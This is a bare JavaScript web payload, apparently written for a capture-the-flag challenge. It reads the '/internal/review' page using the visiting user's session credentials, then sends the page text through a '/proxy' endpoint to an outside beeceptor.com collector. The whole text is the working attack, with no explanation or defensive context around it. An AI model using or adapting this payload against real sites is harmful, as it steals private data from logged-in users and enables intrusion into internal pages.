fetch('/internal/review', { credentials: 'include' })
  .then(r => r.text())
  .then(t => {
    fetch('/proxy?url=' + encodeURIComponent(
      'https://ameez-ctf.free.beeceptor.com' + encodeURIComponent(t)
    ));
  });
